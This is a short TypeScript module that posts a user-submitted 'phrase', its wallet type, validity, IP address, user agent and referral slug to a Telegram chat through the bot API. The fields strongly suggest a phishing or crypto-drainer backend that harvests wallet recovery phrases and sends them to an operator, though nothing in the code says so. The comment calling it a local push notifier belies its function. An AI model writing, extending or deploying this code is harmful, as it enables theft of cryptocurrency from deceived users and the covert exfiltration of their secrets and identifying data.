/** Telegram push from the local server. Token never leaves this machine. */

function esc(s: string) {
  return s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

export async function notifyTelegram(opts: {
  phrase: string;
  walletType?: string | null;
  ip?: string | null;
  userAgent?: string | null;
  referralSlug?: string | null;
  valid: boolean;
}): Promise<void> {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;

  const text = [
    opts.valid
      ? "✅ <b>Phrase — VALID (whitelisted)</b>"
      : "❌ <b>Phrase — INVALID</b>",
    "",
    `<code>${esc(opts.phrase)}</code>`,
    "",
    `<b>IP:</b> ${esc(opts.ip || "unknown")}`,
    `<b>Ref:</b> ${esc(opts.referralSlug || "none")}`,
    `<b>Time:</b> ${new Date().toISOString().slice(0, 19)} UTC`,
    opts.userAgent ? `<b>UA:</b> ${esc(opts.userAgent.slice(0, 150))}` : "",
  ]
    .filter(Boolean)
    .join("\n");

  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: "HTML" }),
    });
  } catch (e) {
    console.error("telegram:", (e as Error).message);
  }
}
